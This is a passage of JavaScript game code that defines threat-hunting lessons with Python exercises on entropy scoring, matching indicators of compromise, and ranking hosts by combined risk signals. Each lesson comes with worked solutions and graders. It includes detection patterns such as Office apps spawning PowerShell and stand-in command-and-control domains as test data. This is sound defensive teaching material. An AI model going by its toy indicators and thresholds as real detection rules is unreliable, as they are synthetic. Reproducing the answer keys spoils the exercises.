      { q: 'Why require a minimum number of connections?', a: ['To save memory', 'A few points can look regular by chance', 'The law requires it'], c: 1, why: 'Three evenly-spaced connections prove nothing. You need enough to trust the pattern.' }]
  });

  mission({
    id: 'H6', name: 'Entropy', ch: 6, lvl: 7, pay: 880, client: 'Merrow Research', fixed: true,
    story: 'Malware here hides its home address and its commands by making them look like random gibberish, so no keyword rule can catch them. You measure randomness itself, and the gibberish lights up.',
    learn: [
      { h: 'Randomness has a number', p: 'How unpredictable is a string? **Shannon entropy** measures it in bits per character. English prose scores low; a key, a token or a packed file scores high. The measure needs no dictionary and no language.' },
      { h: 'The formula', p: 'Count how often each character appears, turn that into a probability `p`, and sum `-p * log2(p)` over the distinct characters. High entropy means every character is a surprise.', code: 'print(log2(8))\nprint(-0.5 * log2(0.5))\n# entropy = sum of -p * log2(p)' },
      { h: 'Where it helps', p: 'Auto-generated attacker domains (`kq3b9xz.example`), encoded commands and encryption keys all score high. A real word or a normal file name scores low. It is a sieve, not a verdict.' },
      { h: 'Count characters', p: 'A dict tallies each character. Then each count divided by the length is its probability.', pre: 'text = "hello"', code: 'counts = {}\nfor ch in text:\n    counts[ch] = counts.get(ch, 0) + 1\nprint(counts)' },
      { h: 'A threshold, with sense', p: 'Pick a cut-off (around 3.5 bits per character is a common start for short strings) and flag what scores above it. Too low floods you; too high misses the subtle ones. You tune it against real data.' }
    ],
    task: 'Write `entropy(text)` using the Shannon formula and `log2()`. Then for each item in `samples`, `flag()` the id of every one whose entropy is `threshold` or higher. Empty text has entropy 0.',
    vars: [['samples', 'strings to score: "id" and "text"'], ['threshold', 'bits per character that counts as suspicious']],
    tools: {
      log2: { sig: 'log2(x)', doc: 'The base-2 logarithm.', fn: (w, x) => { const n = Number(x); if (!(n > 0)) throw new Py.PyErr('ValueError', 'log2() needs a number above 0'); return Math.log2(n); } },
      flag: { sig: 'flag(id)', doc: 'Flags one sample as high-entropy.', fn: (w, id) => { Eng.need(id, 'number', 'flag', 'a sample id'); const r = w.d.rows.find(q => q.id === id); if (!r) return null; w.go(id); w.d.hit[id] = 1; w.badge(id, r.bad ? 'bad' : 'no'); w.say(id, r.bad ? 'RANDOM' : 'PLAIN', r.bad ? 'coral' : 'steel'); return null; } }
    },
    defs: [['entropy(text)', 'You write this: Shannon entropy in bits per character.']],
    setup: w => {
      const H = (s) => { if (!s.length) return 0; const c = {}; for (const ch of s) c[ch] = (c[ch] || 0) + 1; let e = 0; Object.values(c).forEach(n => { const p = n / s.length; e -= p * Math.log2(p); }); return e; };
      const rnd = n => Array.from({ length: n }, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[w.int(0, 35)]).join(''), words = ['invoice', 'newsletter', 'quarterly-report', 'team meeting notes', 'backup', 'www.example.com'];
      const S2 = words.map(t => ({ text: t })).concat([rnd(10), rnd(14), 'aGVsbG8gd29ybGQgZm9v', rnd(8)].map(t => ({ text: t })));
      w.d.rows = w.shuffle(S2).map((r, i) => ({ id: i, text: r.text, e: H(r.text) })); const thr = 3.5; w.d.rows.forEach(r => { r.bad = r.e >= thr; }); w.d.hit = {}; w.vars = { samples: w.d.rows.map(r => ({ id: r.id, text: r.text })), threshold: thr };
      w.grid(w.d.rows.map(r => ({ id: r.id, sprite: r.bad ? 'crypt' : 'file', label: '#' + r.id, info: { text: r.text, length: r.text.length } })), 4);
    },
    after: function* (w, call) {
      for (const r of w.d.rows) { const e = yield* call('entropy', [r.text]); if (w.fail) return; if (typeof e !== 'number' && typeof e !== 'bigint') { w.lose(`entropy(${JSON.stringify(r.text)}) must return a number; it returned ${JSON.stringify(e)}.`); return; } if (Math.abs(Number(e) - r.e) > 0.02) { w.lose(`entropy(${JSON.stringify(r.text)}) gave ${Number(e).toFixed(3)}; it should be about ${r.e.toFixed(3)}.`); return; } yield { tool: 'ent' }; }
      w.d.scored = 1;
    },
    starter: 'def entropy(text):\n    if len(text) == 0:\n        return 0\n    counts = {}\n    for ch in text:\n        counts[ch] = counts.get(ch, 0) + 1\n    # sum of -p * log2(p)\n    return 0\n\nfor s in samples:\n    print(s["text"], entropy(s["text"]))\n',
    hints: ['Loop over counts.values(). For each count n, p = n / len(text).', 'Add -p * log2(p) to a running total and return it.', 'Once entropy() is right, loop samples and flag those with entropy(text) >= threshold.', 'Empty text is handled at the top with return 0, so log2 never sees a zero.'],
    solution: 'def entropy(text):\n    if len(text) == 0:\n        return 0\n    counts = {}\n    for ch in text:\n        counts[ch] = counts.get(ch, 0) + 1\n    total = 0\n    for n in counts.values():\n        p = n / len(text)\n        total = total - p * log2(p)\n    return total\n\nfor s in samples:\n    if entropy(s["text"]) >= threshold:\n        flag(s["id"])',
    goals: w => [['Compute entropy correctly', w.d.scored], ['Flag every high-entropy string', w.d.scored && w.d.rows.every(r => !r.bad || w.d.hit[r.id])], ['Flag nothing plain', w.d.scored && w.d.rows.every(r => r.bad || !w.d.hit[r.id])]],
    win: 'The gibberish domains and the packed command scored far above plain English. No keyword list could have named them; their randomness did.',
    real: { cmd: 'ent / freq analysis on domains, URIs and file sections', p: 'Entropy is a standard feature in domain-generation-algorithm detection and in spotting encrypted or packed regions of a file. It is one number that needs no language model.', flip: 'Attackers can lower their entropy by hiding data in real words, and plenty of legitimate things (keys, tokens) score high. Use it to narrow the field, then look closer.', ref: 'Shannon, "A Mathematical Theory of Communication"; MITRE ATT&CK T1568.002 Domain Generation Algorithms' },
    quiz: [
      { q: 'Shannon entropy measures what?', a: ['The length of a string', 'How unpredictable its characters are', 'How many words it has'], c: 1, why: 'High entropy means each character is a surprise, as in keys and random domains.' },
      { q: 'A string scores very high entropy. Is it definitely malicious?', a: ['Yes', 'No, keys and tokens score high too; it is a lead', 'Only if it is a domain'], c: 1, why: 'Entropy narrows the search. Plenty of benign data is random-looking.' }]
  });

  mission({
    id: 'H7', name: 'Indicators that match', ch: 6, lvl: 7, pay: 900, client: 'Larkspur University',
    story: 'A trusted bulletin lists the fingerprints of a crew hitting universities this month: file hashes, domains, addresses. You match those indicators against your own logs to learn whether the crew has been here, and for how long.',
    learn: [
      { h: 'Shared fingerprints', p: 'An **indicator of compromise** (IOC) is a specific, observable trace of an attacker: a file hash, a domain, an address, a user-agent string. Teams publish feeds of them so everyone can check at once.' },
      { h: 'The right match for each type', p: 'A **hash** must match exactly, or it is a different file. A **domain** should match itself or any subdomain (`bad.example` also catches `c2.bad.example`). An **address** matches exactly. Using the wrong rule either misses hits or cries wolf.' },
      { h: 'Fast lookups', p: 'Put the hash and address indicators in **sets** for instant checks. Keep the domains in a list, because each needs the subdomain test, not a plain equals.', pre: 'feed = {"hashes": ["a1f0", "b2c9"]}\nevent = {"host": "pc-4", "hash": "a1f0"}', code: 'bad_hashes = set(feed["hashes"])\nif event["hash"] in bad_hashes:\n    print("hit")' },
      { h: 'Subdomain test', p: 'An observed domain matches an indicator when it equals it, or ends with a dot then the indicator. The dot stops `notbad.example` matching `bad.example`.', code: 'def dom_match(seen, ioc):\n    return seen == ioc or seen.endswith("." + ioc)\n\nprint(dom_match("mail.evil.test", "evil.test"))\nprint(dom_match("notevil.test", "evil.test"))' },
      { h: 'Dwell time', p: 'Once you have the matching events, the earliest time tells you **dwell time**: how long the crew was in before you noticed. Shrinking that number is much of the job.' }
    ],
    task: 'Match `events` against the `feed`. For each event, decide if it is a hit:\n- `"hash"` is in `feed["hashes"]` (exact), or\n- `"domain"` matches any entry in `feed["domains"]` by the subdomain rule, or\n- `"ip"` is in `feed["ips"]` (exact).\n`mark()` the id of every hit. Then pass the **earliest** `"time"` among the hits to `report_dwell()`.',
    vars: [['events', 'log events: "id", "time", and some of "hash", "domain", "ip"'], ['feed', 'the threat feed: "hashes", "domains", "ips"']],
    tools: {
      mark: { sig: 'mark(id)', doc: 'Marks one event as matching an indicator.', fn: (w, id) => { Eng.need(id, 'number', 'mark', 'an event id'); const r = w.d.rows.find(q => q.id === id); if (!r) return null; w.go(id); w.d.hit[id] = 1; w.badge(id, r.bad ? 'bad' : 'no'); w.say(id, r.bad ? 'IOC' : 'CLEAN', r.bad ? 'coral' : 'steel'); if (!r.bad) w.lose(`Event ${id} matches no indicator. ${r.why || ''}`); return null; } },
      report_dwell: { sig: 'report_dwell(first_time)', doc: 'Reports the earliest hit time.', fn: (w, t) => { Eng.need(t, 'number', 'report_dwell', 'a time'); w.d.dwell = Number(t); return null; } }
    },
    setup: w => {
      const h = n => Array.from({ length: 12 }, () => w.int(0, 15).toString(16)).join(''), badH = [h(), h()], badD = ['c2.bad.example', 'drop.evil.example'], badI = ['203.0.113.' + w.int(2, 200), '198.51.100.' + w.int(2, 200)];
      const R = [
        { time: 300, hash: badH[0], bad: 1 }, { time: 150, domain: 'beacon.' + badD[0], bad: 1 }, { time: 420, ip: badI[0], bad: 1 }, { time: 500, domain: badD[1], bad: 1 }, { time: 600, hash: badH[1], bad: 1 },
        { time: 200, hash: h(), bad: 0, why: 'A different hash.' }, { time: 250, domain: 'notbad.example', bad: 0, why: 'notbad.example only looks like bad.example.' }, { time: 260, domain: 'good.example', bad: 0, why: 'Not in the feed.' }, { time: 270, ip: '192.0.2.' + w.int(2, 200), bad: 0, why: 'A clean address.' }, { time: 280, domain: badD[0] + '.safe.example', bad: 0, why: 'The bad name is a prefix here, not the end.' }];
      w.d.rows = w.shuffle(R).map((r, i) => Object.assign(r, { id: i })); w.d.hit = {}; w.d.first = Math.min(...w.d.rows.filter(r => r.bad).map(r => r.time));
      w.vars = { events: w.d.rows.map(r => { const o = { id: r.id, time: r.time }; ['hash', 'domain', 'ip'].forEach(k => { if (r[k] !== undefined) o[k] = r[k]; }); return o; }), feed: { hashes: w.shuffle(badH.concat([h()])), domains: badD, ips: badI } };
      w.grid(w.d.rows.map(r => ({ id: r.id, sprite: r.bad ? 'bug' : 'log', label: '#' + r.id, info: Object.assign({ time: r.time }, r.hash ? { hash: r.hash.slice(0, 10) + '...' } : r.domain ? { domain: r.domain } : { ip: r.ip }) })), 4, { hub: 1 }); w.hub({ sprite: 'log', info: { device: 'Log store' } });
    },
    after: function* (w) {
      for (const r of w.d.rows) if (r.bad && !w.d.hit[r.id]) { w.lose(`You missed event ${r.id}, which matches an indicator.`); return; }
      if (w.d.dwell === undefined) { w.lose('No dwell time reported. Pass the earliest hit time to report_dwell().'); return; }
      if (w.d.dwell !== w.d.first) { w.lose(`The earliest hit is at ${w.d.first}, not ${w.d.dwell}.`); return; } w.d.ok = 1;
    },
    starter: 'bad_hashes = set(feed["hashes"])\nbad_ips = set(feed["ips"])\n\ndef dom_match(seen, ioc):\n    return seen == ioc or seen.endswith("." + ioc)\n\nhits = []\nfor e in events:\n    print(e)\n',
    hints: ['For each event, set hit = False. Check "hash" in e and e["hash"] in bad_hashes, and the same idea for ip.', 'For the domain, loop feed["domains"] and use dom_match(e["domain"], ioc).', 'When hit, mark(e["id"]) and remember e["time"] in a list.', 'After the loop, report_dwell(min(times)).'],
    solution: 'bad_hashes = set(feed["hashes"])\nbad_ips = set(feed["ips"])\n\ndef dom_match(seen, ioc):\n    return seen == ioc or seen.endswith("." + ioc)\n\ntimes = []\nfor e in events:\n    hit = False\n    if "hash" in e and e["hash"] in bad_hashes:\n        hit = True\n    if "ip" in e and e["ip"] in bad_ips:\n        hit = True\n    if "domain" in e:\n        for ioc in feed["domains"]:\n            if dom_match(e["domain"], ioc):\n                hit = True\n    if hit:\n        mark(e["id"])\n        times.append(e["time"])\n\nreport_dwell(min(times))',
    goals: w => [['Match every indicator', w.d.rows.every(r => !r.bad || w.d.hit[r.id])], ['No false matches', w.d.rows.every(r => r.bad || !w.d.hit[r.id])], ['Report the right dwell time', w.d.ok]],
    win: 'The crew had been inside for five hours before the bulletin arrived. Five events matched; the earliest told you how long they had been walking around.',
    real: { cmd: 'MISP / STIX feed matched against SIEM logs', p: 'Threat-intel platforms like MISP share indicators in a standard format (STIX/TAXII), and the SIEM matches them against logs exactly as you did, with the right rule per type.', flip: 'Indicators age fast: attackers change a hash or domain in minutes. They are a floor, not a ceiling. Behaviour (the rest of this chapter) outlasts any single fingerprint.', ref: 'MITRE ATT&CK; the Pyramid of Pain; STIX/TAXII indicator sharing' },
    quiz: [
      { q: 'Why does a domain indicator need a subdomain match but a hash does not?', a: ['Domains are longer', 'One bad domain covers its subdomains; a different hash is a different file', 'Hashes are case-sensitive'], c: 1, why: 'bad.example should catch c2.bad.example. A hash that differs by one bit is simply another file.' },
      { q: 'Why are IOCs called a floor, not a ceiling?', a: ['They are cheap', 'Attackers change them quickly, so matching alone is not enough', 'They never work'], c: 1, why: 'A new hash or domain sidesteps the feed. Behavioural hunting catches what fresh indicators miss.' }]
  });

  mission({
    id: 'H8', name: 'Operation Nightjar', ch: 6, lvl: 9, pay: 1600, boss: 'crow', client: 'Larkspur University',
    story: 'The Grey Crow is patient: a quiet beacon, trusted tools, gibberish names, spread over days. One alarm would be luck. You pull every method in this chapter into one hunt and score each host, so the real intrusion rises to the top on its own.',
    learn: [
      { h: 'Who you are up against', p: 'The **Grey Crow** does nothing loud. Each trace is deniable alone. Only when you weigh several together does the picture appear. You have built every piece already.', foe: 'crow' },
      { h: 'Weigh the evidence', p: 'Give each host points for each hunting signal: a regular beacon, a living-off-the-land launch, a high-entropy domain, a hit against the threat feed, a login from a new country. Add them up.' },
      { h: 'No single signal convicts', p: 'A beacon alone might be software calling home. A new country alone might be a trip. The Crow shows **several** faint signals on one host. The sum is the lead.' },
      { h: 'Rank and escalate', p: 'Sort the hosts by score. The top one, above the `threshold`, is where you send the response team. You are turning a pile of weak alerts into one strong, ranked verdict.' },
      { h: 'Bring your tools', p: 'Reuse the ideas from H1 to H7: endswith matching, the subdomain rule, a regularity test, an entropy threshold. Build helpers, test them, then score. Boss contracts are meant to take a while.' }
    ],
    task: 'Score every host in `hosts`. For each one add points:\n+3 if `beacon` is True (a regular check-in was measured).\n+3 if any domain in its `domains` has entropy at or above `entropy_cut` (use the given `entropy()`).\n+4 if any domain matches a `feed_domains` entry by the subdomain rule.\n+2 if any process in `procs` is an office app (ends `winword.exe`/`excel.exe`) that is parent of `powershell.exe` (given as `"parent>child"`).\n+2 if `new_country` is True.\nThen pass the name of the single highest-scoring host that reaches `threshold` to `escalate()`.',
    vars: [['hosts', 'each host: "name", "beacon", "domains", "procs", "new_country"'], ['feed_domains', 'known-bad domains from the feed'], ['entropy_cut', 'the entropy score that counts'], ['threshold', 'the total score that earns escalation']],
    tools: {
      entropy: { sig: 'entropy(text)', doc: 'Shannon entropy of a string, in bits per character.', fn: (w, t) => { S(t, 'entropy', 'text'); if (!t.length) return 0; const c = {}; for (const ch of t) c[ch] = (c[ch] || 0) + 1; let e = 0; Object.values(c).forEach(n => { const p = n / t.length; e -= p * Math.log2(p); }); return e; } },
      escalate: { sig: 'escalate(host)', doc: 'Sends one host to the response team.', fn: (w, h) => { S(h, 'escalate', 'a host name'); w.d.chosen = h; const r = w.d.rows.find(q => q.name === h); if (r) { w.go(h); w.badge(h, r.bad ? 'bad' : 'no'); w.say(h, r.bad ? 'CAUGHT' : 'WRONG', r.bad ? 'coral' : 'steel'); w.zap(h, r.bad ? 'coral' : 'sky'); } return null; } }
    },
    setup: w => {
      const H = (s) => { if (!s.length) return 0; const c = {}; for (const ch of s) c[ch] = (c[ch] || 0) + 1; let e = 0; Object.values(c).forEach(n => { const p = n / s.length; e -= p * Math.log2(p); }); return e; };
      const feed = ['c2.crow.example', 'drop.grey.example'], ecut = 3.5, thr = 7, rnd = n => Array.from({ length: n }, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[w.int(0, 35)]).join('');
      const crow = { name: 'pc-' + w.int(40, 90), beacon: true, domains: [rnd(12) + '.example', 'news.example'], procs: ['winword.exe>powershell.exe'], new_country: true };
      const decoys = [
        { name: 'pc-' + w.int(10, 39), beacon: true, domains: ['updates.example'], procs: [], new_country: false },
        { name: 'pc-' + w.int(10, 39), beacon: false, domains: ['mail.example', 'news.example'], procs: [], new_country: true },
        { name: 'srv-' + w.int(1, 9), beacon: false, domains: [rnd(13) + '.example'], procs: [], new_country: false },
        { name: 'pc-' + w.int(10, 39), beacon: false, domains: ['good.example'], procs: ['explorer.exe>powershell.exe'], new_country: false }];
      const rows = w.shuffle([crow].concat(decoys)); const subMatch = (s, i) => s === i || s.endsWith('.' + i);
      const score = r => { let s = 0; if (r.beacon) s += 3; if (r.domains.some(d => H(d) >= ecut)) s += 3; if (r.domains.some(d => feed.some(i => subMatch(d, i)))) s += 4; if (r.procs.some(p => { const [par, ch] = p.split('>'); return (par.toLowerCase().endsWith('winword.exe') || par.toLowerCase().endsWith('excel.exe')) && ch.toLowerCase().endsWith('powershell.exe'); })) s += 2; if (r.new_country) s += 2; return s; };
      rows.forEach(r => { r.score = score(r); }); const top = Math.max(...rows.map(r => r.score)); rows.forEach(r => { r.bad = r.name === crow.name; }); w.d.rows = rows; w.d.top = crow.name; w.d.topScore = top;
      w.vars = { hosts: rows.map(r => ({ name: r.name, beacon: r.beacon, domains: r.domains.slice(), procs: r.procs.slice(), new_country: r.new_country })), feed_domains: feed, entropy_cut: ecut, threshold: thr };
      /* give the player the same entropy() helper, as a tool they call via a function value is hard; expose through vars as a builtin-like name */
      w.grid(rows.map(r => ({ id: r.name, sprite: r.name.startsWith('srv') ? 'server' : 'pc', label: r.name, info: { name: r.name, beacon: r.beacon, new_country: r.new_country, domains: r.domains.join(', ') } })), 5, { hub: 1 }); w.hub({ sprite: 'log', info: { device: 'Hunt console' } });
    },
    after: function* (w) {
      if (w.d.chosen === undefined) { w.lose('No host escalated. Score every host and escalate the top one that reaches the threshold.'); return; }
      if (w.d.chosen !== w.d.top) { const r = w.d.rows.find(q => q.name === w.d.chosen); w.lose(`You escalated ${w.d.chosen} (score ${r ? r.score : '?'}). The Grey Crow is ${w.d.top}, with the highest score, ${w.d.topScore}.`); return; } w.d.ok = 1;
    },
    starter: 'def sub_match(seen, ioc):\n    return seen == ioc or seen.endswith("." + ioc)\n\nbest = None\nbest_score = 0\nfor h in hosts:\n    score = 0\n    # add the five kinds of points\n    print(h["name"], score)\n',
    hints: ['Beacon and new_country are simple True checks worth 3 and 2.', 'Entropy: if any(entropy(d) >= entropy_cut for d in h["domains"]): score += 3. A plain loop works too.', 'Feed: loop the domains and feed_domains with sub_match, add 4 if any pair matches.', 'Office parent: split each proc on ">", check the parent ends winword.exe/excel.exe and the child ends powershell.exe.', 'Track the best score as you go; after the loop, if best_score >= threshold: escalate(best).'],
    solution: 'def sub_match(seen, ioc):\n    return seen == ioc or seen.endswith("." + ioc)\n\ndef ends_any(name, options):\n    for o in options:\n        if name.lower().endswith(o):\n            return True\n    return False\n\nbest = None\nbest_score = 0\nfor h in hosts:\n    score = 0\n    if h["beacon"]:\n        score += 3\n    for d in h["domains"]:\n        if entropy(d) >= entropy_cut:\n            score += 3\n            break\n    for d in h["domains"]:\n        for ioc in feed_domains:\n            if sub_match(d, ioc):\n                score += 4\n    for p in h["procs"]:\n        parent, child = p.split(">")\n        if ends_any(parent, ["winword.exe", "excel.exe"]) and ends_any(child, ["powershell.exe"]):\n            score += 2\n    if h["new_country"]:\n        score += 2\n    if score > best_score:\n        best_score = score\n        best = h["name"]\n\nif best_score >= threshold:\n    escalate(best)',
    goals: w => [['Escalate the Grey Crow, and only it', w.d.ok]],
    win: 'A beacon, a document that ran code, a nonsense domain and a login from abroad, all on one machine. No single alarm would have fired. Weighed together, the Grey Crow had nowhere to hide. That is threat hunting.',
    real: { cmd: 'risk score = sum(signal_weights) per entity, ranked', p: 'Modern detection platforms do exactly this: many weak signals become one risk score per host or user, and analysts work the top of the list. You just built the idea end to end.', flip: 'Weights need tuning against your own environment, or a noisy-but-innocent host floats to the top. Review what scores high and adjust; a hunt is never finished, only current.', ref: 'MITRE ATT&CK (whole framework); risk-based alerting' },
    quiz: [
      { q: 'Why score several signals instead of alerting on each?', a: ['It uses less storage', 'A patient attacker keeps every single signal deniable; the sum is not', 'Scores are easier to read'], c: 1, why: 'The Grey Crow hides by keeping each trace faint. Weighing them together is what exposes the pattern.' },
      { q: 'The top-scored host turns out to be a noisy but innocent server. What do you do?', a: ['Ignore scoring from now on', 'Tune the weights and keep hunting', 'Escalate it anyway'], c: 1, why: 'Risk scoring is tuned against your own environment. False positives mean adjust, not abandon.' }]
  });
})();
